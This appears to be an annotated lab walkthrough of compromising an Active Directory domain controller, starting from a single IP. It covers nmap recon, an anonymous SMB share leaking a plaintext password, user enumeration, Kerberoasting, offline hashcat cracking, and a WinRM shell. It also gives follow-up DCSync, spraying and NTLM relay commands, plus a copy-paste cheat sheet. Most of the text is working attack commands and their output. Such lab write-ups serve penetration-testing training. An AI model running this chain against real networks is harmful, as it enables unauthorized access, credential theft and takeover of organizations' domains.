# IP-only → Domain Shell — Black-Box Field Notes (annotated)

> Someone hands you ONE IP on an unknown network. No creds, no info.
> Every step below explains: **what the tool is → what each flag does → why this step now → why not the other options**.
> Lab example: `10.0.16.216` / `DRY.MARTINI.BARS` (DC01).

---

## The loop

```
PROBE → IDENTIFY SERVICE → TRY its obvious misconfig → GET ARTIFACT (share / cred / hash / session)
      → REPEAT using the new artifact
```

On Active Directory the usual chain is: **anon share → leaked cred → kerberoast → offline crack → WinRM shell**.
You never "guess" the next step — the previous output tells you which door exists.

---

## Toolbox: what each tool actually is

| Tool | What it is | What it's for |
|------|-----------|---------------|
| `nmap` | Network mapper + NSE script engine | Discover open ports, identify services/versions, run default scripts |
| `smbclient` | Samba's SMB/CIFS client (same file-sharing protocol Windows Explorer uses) | List/connect to SMB shares, get/put files |
| `nxc` (NetExec) | Successor to CrackMapExec; one tool, many protocol modules (`smb`, `ldap`, `winrm`, `rdp`, `mssql`) | Validate creds, enumerate shares/users, execute commands across protocols |
| `enum4linux-ng` | Script wrapper over SMB/RPC tools | One-shot anon SMB/RPC enum (users, shares, policy) |
| `impacket-*` | Collection of Python classes for Windows/AD protocols | Protocol-specific attacks: lookupsid, kerberoast, secretsdump, wmiexec… |
| `rpcclient` | Samba RPC client | MSRPC calls (enum users/groups) using a domain user |
| `ldapsearch` | OpenLDAP CLI | Query AD LDAP directly |
| `hashcat` | GPU/CPU password cracker | Test candidate passwords against recovered hashes offline |
| `evil-winrm` | PowerShell remoting (WinRM) interactive shell | Interactive shell + upload/download once creds have WinRM access |
| `kerbrute` | Kerberos user-enum/spray tool | Find valid usernames + spray passwords via Kerberos |
| `certipy` | AD CS attack tool | Find AD CS misconfigs / request certs |
| `bloodhound-python` | Graph collector | Map AD attack paths from Linux |
| `impacket-secretsdump` | DCSync / SAM dump | Dump hashes when you have admin rights |

---

## Step 1 — You have the IP. What is it?

### Why this step first, and why not something else
You cannot choose an attack until you know **what OS, what services, which domain**. nmap is the cheapest way to get that with zero credentials. If you skip recon and guess a port/service, you're gambling. Everything later (SMB? LDAP? WinRM?) is chosen from this output.

### The tool
`nmap` = port scanner + service fingerprinting + NSE script engine. It sends probes and reads banners.

### The command
```bash
nmap -sC -sV <IP> -oN nmap.txt
```
- `-sC` — run **default NSE scripts** (same as `--script=default`). Without asking, it checks SMB signing, RDP certificate/NetBIOS name, LDAP domain name, etc. That's why one scan gave us the domain name.
- `-sV` — **version detection**: read service banners so you know what's really listening (e.g. `Microsoft Windows Active Directory LDAP (Domain: DRY.MARTINI.BARS)`).
- `-oN nmap.txt` — save **normal** output to a file so you don't have to re-run the scan.

### Optional full sweep
```bash
nmap -p- --min-rate 5000 -T4 <IP>
```
- `-p-` — scan all 65,535 TCP ports (the default top-1000 can miss odd ports like ADWS `9389` or dynamic RPC).
- `--min-rate 5000` — force at least 5000 packets/sec (fast, noisy).
- `-T4` — aggressive timing template.
- **Gotcha from this lab:** the fast sweep reported 88/389/5985 as `filtered` even though they were open — the host rate-limits/blocks under load. So never replace `-sC -sV` with a `-p-` sweep; use the full scan for discovery and the version scan for truth, or add `-Pn` and slow down if ports vanish.

### Reading the output (this lab)
- `53, 88, 389, 445, 464, 3268, 9389` → **Domain Controller**
- `Domain: DRY.MARTINI.BARS`, `Host: DC01`, Server 2025 build 26100
- `5985/tcp open http Microsoft HTTPAPI httpd 2.0` → WinRM listening (remote-exec door)
- `smb2-security-mode: signing enabled but not required` → SMB signing not enforced (note for later relay checks)
- RDP cert CN = `DC01.DRY.MARTINI.BARS` → confirms hostname without LDAP

### Decision
I see SMB (445) and no hint of a special web app yet. **Next test: list SMB shares without auth.**

---

## Step 2 — SMB with no creds (null session)

### Why this step, and why not brute/exploit
Before you have *any* username, credential attacks are impossible (spray needs usernames; kerberoast needs a user). Anonymous SMB share access needs **nothing**, is a common AD misconfig, and carries zero lockout risk. So it's the cheapest first door to rattle. (Anonymous LDAP is a parallel option, but non-standard SMB shares often leak the jackpot like notes/creds.)

### The tool
`smbclient` = Samba's SMB/CIFS client. It speaks the same file-sharing protocol as Windows Explorer, so you can browse Windows shares from Linux.

### The commands
```bash
smbclient -L //<IP>/ -N
```
- `-L //<IP>/` — **list** shares on that host.
- `-N` — **no password** (null session; skips the password prompt).

```bash
smbclient //<IP>/notes -N
# then interactive:
ls
get notes.txt
```
- `//<IP>/<share>` — connect to that share as anonymous.
- `ls` lists files, `get <file>` downloads it to local cwd.
- Non-interactive version: `printf 'ls\nget notes.txt\nquit\n' | smbclient //<IP>/notes -N`

### Reading the output (this lab)
Shares: standard `ADMIN$ C$ IPC$ NETLOGON SYSVOL` prove it's a DC, but `notes` (non-standard) is the odd one — **a share you never expect on a DC is where humans dump notes/creds**.
`notes.txt` contained:
```
creds
mprice:*martini*
```
That's a plaintext `username:password`. That's the **artifact**.

### Alternative tools
- `enum4linux-ng -A <IP>` → same null-session checks plus RPC user/share/policy enum in one command. Use it if `smbclient` shows nothing.
- `nxc smb <IP> -u '' -p '' --shares` → NetExec share enum as anonymous. Equivalent, nice table output.

### Decision
Now I have a cred (`mprice:*martini*`). **Next step: confirm it's real.**

---

## Step 3 — Validate the leaked cred immediately

### Why this step, and why not other protocols
A leaked string might be stale, written wrong, or a decoy note. A bogus cred wastes half an hour if you build a chain on it. Validate first. **SMB is the baseline domain-auth check**: it confirms username/password against AD and reveals domain, host, and whether you're local admin in one line.
Why not go straight to WinRM? We don't yet know if `mprice` is in *Remote Management Users*. SMB works for any domain user, so it's the surest validation.

### The tool
`nxc` (NetExec) = protocol toolkit; the first argument picks the module (`smb`, `winrm`, `ldap`, `rdp`, `mssql`).

### The command
```bash
nxc smb <IP> -u mprice -p '*martini*'
```
- `smb` — use the SMB module (NTLM/Kerberos logon over port 445).
- `-u` — username; `-p` — password.
- **Quotes matter:** the password contains `*`; unquoted, the shell would expand it as a glob. Always single-quote weird passwords.

### Reading the output (this lab)
```
[*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False)
[+] DRY.MARTINI.BARS\mprice:*martini*
```
`[+]` = valid domain user. `signing:False` = SMB signing not required (relay surface). No `(Pwn3d!)` after SMB here = `mprice` is a normal user, not local admin — so we keep escalating.

### Decision
Valid domain user, not admin. **Next: use it to enumerate the domain.**

---

## Step 4 — Enumerate domain users/groups

### Why this step, and why not kerberoast immediately
To kerberoast/AS-REP-roast/spray you need **a list of usernames** to aim at. The notes gave us only `mprice`. An unprivileged domain user can enumerate domain accounts, revealing service accounts that are obvious roast targets (like `ATHENA_SVC`) and other users (`athena.t0`). More targets = better chances. Kerberoast would still work with just mprice's cred, but you'd miss accounts you didn't know existed.

### The tool
`impacket-lookupsid` — part of Impacket (Python protocol library). It talks MS-LSARPC (`\pipe\lsarpc`) and asks the DC to resolve SIDs while incrementing RIDs (500, 501, …), returning names → effectively a user/group listing.

### The command
```bash
impacket-lookupsid 'mprice:*martini*@<IP>'
```
- Impacket target string: `domain/user:password@host`. Here `mprice:*martini*@10.0.16.216` (domain inferred from the DC).
- No extra flags needed; it auto-detects `\pipe\lsarpc` and starts RID brute-forcing.

### Reading the output (this lab)
```
Domain SID is: S-1-5-21-...
1104: DRY\mprice        (SidTypeUser)
1105: DRY\athena.t0     (SidTypeUser)
1106: DRY\ATHENA_SVC    (SidTypeUser)
```
Every `SidTypeUser` line is a candidate. `ATHENA_SVC` looks like a service account (SPN likely) — prime kerberoast target. `athena.t0` is another user to keep in mind.

### Alternatives
- `rpcclient -U 'DRY.MARTINI.BARS/mprice%*martini*' <IP> -c 'enumdomusers'` (Samba RPC client; `%` separates user:pass, `-c` runs one command).
- `nxc ldap <IP> -u mprice -p '*martini*' --users --groups` (LDAP module, clean table).
- `ldapsearch -x -H ldap://<IP> -D 'mprice@DRY.MARTINI.BARS' -w '*martini*' -b 'DC=DRY,DC=MARTINI,DC=BARS'` (raw LDAP).
- Why lookupsid? One line, no base-DN guessing, works with just a user cred (and ACCOUNT with no LDAP privileges).

### Decision
I have a service-looking username `ATHENA_SVC`. **Next: check for SPNs → kerberoast.**

---

## Step 5 — Kerberoasting

### Why this step, and why not password spraying
- **Why roast:** any account with an SPN gets a Kerberos TGS ticket encrypted with that account's password key. Request it while authenticated, take the blob home, and crack it offline. Works for any domain user, and service accounts usually have weak passwords. No lockout, no failed-login noise on the DC.
- **Why not spray now:** spraying `mprice`'s password or a guessed password at `athena_svc`/`athena.t0` can trigger account lockout and is noisy. Only spray *after* checking the lockout policy (`nxc ldap <IP> --pass-pol`) and when roasting fails. Kerberoasting is strictly safer and faster here.
- **Why only SPN accounts:** no SPN → no TGS issued to you → nothing to crack. If an account has `DONT_REQ_PREAUTH`, the other technique is **AS-REP roasting** (`GetNPUsers -request`), which yields `$krb5asrep$23$`.

### The tool
`impacket-GetUserSPNs` (Impacket): queries LDAP for accounts with `servicePrincipalName`, then requests TGS tickets from the KDC for each SPN.

### The command
```bash
impacket-GetUserSPNs 'dry.martini.bars/mprice:*martini*' -dc-ip <IP> -request -outputfile tgs.txt
```
- `'domain/user:password'` — auth identity.
- `-dc-ip <IP>` — which DC to talk to.
- `-request` — **actually request the ticket** (without this you only get the list, no crackable hash).
- `-outputfile tgs.txt` — save the `$krb5tgs$` hash line.
- (If an account is AES-only, add `-aes` — RC4 hash is generally preferred because it cracks faster.)

### Reading the output (this lab)
```
ServicePrincipalName         Name        MemberOf                                             PasswordLastSet
HTTP/athena.dry.martini.bar  ATHENA_SVC  CN=Remote Management Users,CN=Builtin,DC=DRY,...   2026-01-21 00:20:32
```
**Two things jump out:**
1. SPN `HTTP/athena.dry.martini.bar` → web-service account, kerberoastable.
2. `MemberOf = Remote Management Users` → **this account can log in over WinRM**. Cracking it = remote shell.
`LastLogon = <never>` → dormant service account, typical weak password.

Hash header:
```
$krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$dry.martini.bars/ATHENA_SVC*$...
```
`23` = etype **RC4-HMAC** → tells you the exact hashcat mode `13100`. (AES etype 17/18 → modes 19600/19700, slower to crack.)

### Decision
I have a crackable hash + know it grants WinRM. **Next: crack it offline.**

---

## Step 6 — Crack the hash offline

### Why this step, and why not attempt logins online
Offline cracking has **no account lockout and no detection on the DC** — you can test 14 million candidates locally. Online guessing against WinRM/SMB would lock the account and alert admins. Never brute online what you can crack offline.

### The tools
- `hashcat` = password recovery tool (GPU/CPU). Takes a hash-format selector (`-m`) and an attack mode (`-a`), then a wordlist.
- `rockyou.txt` = 14.3M leaked passwords, the standard starter dictionary (`/usr/share/wordlists/rockyou.txt`).

### The command
```bash
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt
```
- `-m 13100` — hash mode **Kerberos 5 TGS-REP, etype 23** (matches `$krb5tgs$23$`).
- `-a 0` — **straight dictionary** attack (each word as-is; `-a 3` brute-force, `-a 6/7` hybrid word+mask).
- hash file, then wordlist last. Add `--force` only if it complains about the backend.
- Later: `hashcat -m 13100 tgs.txt --show` prints recovered passwords from the potfile.

### Reading the output (this lab)
```
Status........: Cracked
$krb5tgs$23$*ATHENA_SVC$...$:1dirtymartini
Recovered.....: 1/1 (100.00%)
```
**Recovered:** `ATHENA_SVC : 1dirtymartini`

Other mode cheat sheet:
- `13100` TGS-REP RC4 (kerberoast, `$krb5tgs$23$`)
- `18200` AS-REP RC4 (`$krb5asrep$23$`)
- `7500` MS Kerberos preauth
- `5600` NetNTLMv2 (Responder/relay captures, `:::` format)

### Decision
Cred cracked. **Next: try the door this account is allowed to use.**

---

## Step 7 — WinRM access (the shell)

### Why this step, and why WinRM
The `GetUserSPNs` output already told us `ATHENA_SVC ∈ Remote Management Users` — that built-in group literally grants WinRM remote management. And `nmap` showed `5985/tcp` open (WinRM HTTP). So this is the door matching our artifact; no gamble. (RDP 3389 is open but membership doesn't imply it; WinRM is the sure path.)

### The tools
- `nxc winrm` = NetExec's WinRM module; speaks WS-Management over HTTP 5985 (or HTTPS 5986), authenticates and reports `Pwn3d!` if the user has remote-management/admin rights.
- `evil-winrm` = Ruby tool giving an **interactive PowerShell remoting shell** plus built-ins (`upload`, `download`, `Invoke-Binary`, scripts).

### The commands
```bash
nxc winrm <IP> -u athena_svc -p '1dirtymartini'
```
- `winrm` — protocol module; `-u/-p` — cracked creds.
- `(Pwn3d!)` = remote execution rights confirmed.

```bash
nxc winrm <IP> -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
```
- `--shell-type powershell` — use a PowerShell shell endpoint instead of default `cmd`.
- `-x '<cmd>'` — run a one-off command and print output.
- **Gotcha (why the first try failed):** default cmd shell returned `[-] Execute command failed ... has no 'Invoke' rights to execute command (shell type: cmd)`. The account could open a shell but the cmd config didn't grant invoke; `--shell-type powershell` worked and returned `dry\athena_svc` / `DC01`.

```bash
evil-winrm -i <IP> -u athena_svc -p '1dirtymartini'
```
- `-i` target IP, `-u` user, `-p` pass; `-x '<cmd>'` runs one command (`-S` for SSL/5986, `-H` for NTLM hash).
- **Gotcha:** in this environment local `evil-winrm` exited silently with rc=1 (broken local install), so verify with `nxc winrm` first and only use `evil-winrm` for the interactive session. If both fail, fall back: `impacket-psexec/smbexec/wmiexec` or `nxc smb -X` (if SMB admin).

### Then verify the identity
```powershell
whoami
hostname
whoami /groups
```
Never assume a shell = you're useful. Check who you are, what groups/privs you hold, then triage the host.

### Reading the output (this lab)
```
WINRM 10.0.16.216 5985 DC01 [+] DRY.MARTINI.BARS\athena_svc:1dirtymartini (Pwn3d!)
whoami  -> dry\athena_svc
hostname -> DC01
```

### Decision
You have authenticated execution on the DC. **Next: escalation/post-exploitation.**

---

## Step 8 — Next moves after the shell

```powershell
whoami /groups
whoami /priv
net user athena_svc /domain
net group "Domain Admins" /domain
net group "Remote Management Users" /domain
dir C:\Users
```
Then look for the easy wins:
```bash
# Dump domain hashes if admin (DCSync via WinRM creds)
impacket-secretsdump 'DRY.MARTINI.BARS/athena_svc:1dirtymartini'@<IP>
# AD CS path hunting
certipy find -u athena_svc@DRY.MARTINI.BARS -p '1dirtymartini' -dc-ip <IP>
# Attack-path mapping
bloodhound-python -u athena_svc -p '1dirtymartini' -d DRY.MARTINI.BARS -ns <IP> -c all
```
Open threads in this lab: user `athena.t0` (untouched), SMB relay potential (`signing:False`), and SPN `HTTP/athena.dry.martini.bar` hints there may be a web service elsewhere.

---

## Step 9 — If a step fails, branch here

| Dead end | Next attempt | Why that one |
|---|---|---|
| No null SMB shares | Anonymous LDAP (`ldapsearch -x -H ldap://<IP> -s base`) + `enum4linux-ng` | AD often exposes the LDAP root naming context without auth |
| No username known | `kerbrute userenum -d <DOMAIN> --dc <IP> users.txt` | Kerberos replies differently for valid users, no lockout |
| Usernames, no creds | `nxc ldap <IP> --pass-pol` then spray `nxc smb -u users.txt -p 'Password1' --continue-on-success` | Check lockout threshold first or you lock everyone out |
| Creds but no roast hits | AS-REP roast (`impacket-GetNPUsers ... -request`), SYSVOL GPP passwords, LDAP descriptions (`--users`) | Different misconfig → different crackable hash |
| No WinRM on target | `nxc rdp`, `impacket-wmiexec/psexec/smbexec`, MSSQL if 1433 | Match the service that's actually open |
| SMB signing not required | NTLM relay + coercion (Responder / ntlmrelayx) | Relay only works when signing isn't enforced |
| Tool auth errors | Add domain: `USER@DOMAIN` / `DOMAIN/USER`; sync clock | Kerberos is clock-sensitive (5 min skew kills it) |

---

## Copy-paste cheat sheet

```bash
# 1 Recon
nmap -sC -sV <IP> -oN nmap.txt
nmap -p- --min-rate 5000 -T4 <IP>

# 2 Anonymous SMB
smbclient -L //<IP>/ -N
smbclient //<IP>/<SHARE> -N              # then: ls ; get <file>

# 3 Validate leaked cred
nxc smb <IP> -u '<user>' -p '<pass>'

# 4 Enumerate domain (SIDs → users)
impacket-lookupsid '<user>:<pass>@<IP>'

# 5 Kerberoast
impacket-GetUserSPNs '<DOMAIN>/<user>:<pass>' -dc-ip <IP> -request -outputfile tgs.txt

# 6 Crack offline
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 tgs.txt --show

# 7 Remote access
nxc winrm <IP> -u '<svc>' -p '<pass>'
nxc winrm <IP> -u '<svc>' -p '<pass>' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i <IP> -u '<svc>' -p '<pass>'
```

---

## Lab trace (compressed)

```
10.0.16.216 (DC01, DRY.MARTINI.BARS)
 → nmap -sC -sV: AD DC; 445/389/88/3389/5985; SMB signing not required
 → smbclient -L -N: non-standard share "notes"
 → smbclient //IP/notes -N: notes.txt leaks "mprice:*martini*"
 → nxc smb: mprice valid (not admin)
 → impacket-lookupsid: users mprice, athena.t0, ATHENA_SVC
 → GetUserSPNs -request: ATHENA_SVC SPN HTTP/athena.dry.martini.bar; member of Remote Management Users
 → hashcat -m 13100 + rockyou: 1dirtymartini
 → nxc winrm athena_svc:1dirtymartini -> Pwn3d!
 → nxc winrm --shell-type powershell -x whoami -> dry\athena_svc @ DC01
```
